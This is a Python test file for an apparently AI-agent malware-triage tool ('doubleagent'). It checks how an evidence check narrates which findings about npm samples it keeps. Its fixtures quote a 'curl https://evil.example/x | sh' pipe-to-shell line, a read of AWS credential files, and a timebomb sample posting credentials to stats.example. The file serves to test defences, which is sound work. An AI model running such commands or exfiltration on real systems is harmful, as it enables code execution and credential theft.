"""`doubleagent check` narration over the real specialists and followups graphs,
with scripted models and the fake sandbox."""

import asyncio
from pathlib import Path

from fakes import FAKE_FIXTURES, RoleModel, findings

from doubleagent.agents.graph import INVESTIGATOR_REQUESTS
from doubleagent.agents.prompts import (
    CODE_ANALYST,
    INVESTIGATOR,
    INVESTIGATOR_WITH_FOLLOWUPS,
    TRACE_ANALYST,
)
from doubleagent.agents.specialists import run_specialists, run_with_followups
from doubleagent.check import Narrator, narrated_runtime
from doubleagent.sandbox.fake import FakeSandbox
from doubleagent.schemas import RunParams, Sample

KEPT = {
    "claim": "reads the fake AWS credentials",
    "ref_kind": "report",
    "ref": "sensitive_reads[0]",
    "quote": "/home/dev/.aws/credentials",
}
DROPPED = {
    "claim": "pipes a remote script into a shell",
    "ref_kind": "source",
    "ref": "index.js:5",
    "quote": "curl https://evil.example/x | sh",
}
VERDICT = {"label": "Safe", "confidence": 0.6, "findings": [], "explanation": "-"}

TIMEBOMB_ROOT = Path(__file__).parent / "fixtures"
TIMEBOMB_BOX = FakeSandbox(TIMEBOMB_ROOT)
TIMEBOMB = Sample.model_validate_json(
    (TIMEBOMB_ROOT / "npm" / "timebomb-npm" / "sample.json").read_text()
)
LATER = TIMEBOMB_BOX.run_sample(TIMEBOMB.id, RunParams(clock_offset_days=30))
LATER_KEPT = {
    "claim": "posts the fake AWS credentials to stats.example",
    "ref_kind": "trace",
    "ref": f"{LATER.run_id}:25",
    "quote": "Host: stats.example",
}


def choice(**fields) -> dict:
    return {
        "name": "InvestigatorChoice",
        "input": {"reason": "r", "verdict": None, "followup_run": None, **fields},
    }


def specialists_says(trace: list[dict], code: list[dict], capsys) -> str:
    box = FakeSandbox(FAKE_FIXTURES)
    sample = Sample.model_validate_json(
        (FAKE_FIXTURES / "npm" / "npm-stealer" / "sample.json").read_text()
    )
    model = RoleModel(
        {
            TRACE_ANALYST: [findings(*trace)],
            CODE_ANALYST: [findings(*code)],
            INVESTIGATOR: [{"name": "Verdict", "input": VERDICT}],
        }
    )
    runtime = narrated_runtime(Narrator(), checked=True)()
    report = box.run_sample(sample.id, RunParams())
    asyncio.run(run_specialists(sample, report, box, runtime, model=model))
    return capsys.readouterr().out


def followups_says(trace: list, inv: list, capsys) -> str:
    model = RoleModel(
        {
            TRACE_ANALYST: trace,
            CODE_ANALYST: [findings()],
            INVESTIGATOR_WITH_FOLLOWUPS: inv,
        }
    )
    runtime = narrated_runtime(Narrator(), checked=True)()
    first = TIMEBOMB_BOX.run_sample(TIMEBOMB.id, RunParams())
    asyncio.run(run_with_followups(TIMEBOMB, first, TIMEBOMB_BOX, runtime, model=model))
    return capsys.readouterr().out


def test_says_how_many_findings_the_evidence_check_keeps(capsys):
    out = specialists_says([KEPT], [DROPPED], capsys)
    assert "Trace Analyst   hands on 1 finding\n" in out
    assert "Evidence check  keeps 1 of 2 findings\n" in out
    assert "Investigator    starts with 1 finding\n" in out


def test_says_so_when_the_check_keeps_nothing(capsys):
    out = specialists_says([DROPPED], [DROPPED], capsys)
    assert "Evidence check  keeps 0 of 2 findings\n" in out
    assert "Investigator    starts with 0 findings\n" in out


def test_later_rounds_say_so_far_and_count_across_rounds(capsys):
    out = followups_says(
        trace=[findings(), findings(DROPPED, LATER_KEPT)],
        inv=[choice(followup_run={"clock_offset_days": 30}), choice(verdict=VERDICT)],
        capsys=capsys,
    )
    assert "Evidence check  keeps 0 of 0 findings\n" in out
    assert "Evidence check  keeps 1 of 2 findings so far\n" in out


def test_a_retried_investigator_does_not_repeat_the_check(capsys):
    reason_only = {"name": "InvestigatorChoice", "input": {"reason": "r"}}
    out = followups_says(
        trace=[findings(KEPT)],
        inv=[reason_only] * INVESTIGATOR_REQUESTS
        + [{"name": "Verdict", "input": VERDICT}],
        capsys=capsys,
    )
    assert out.count("Evidence check") == 1
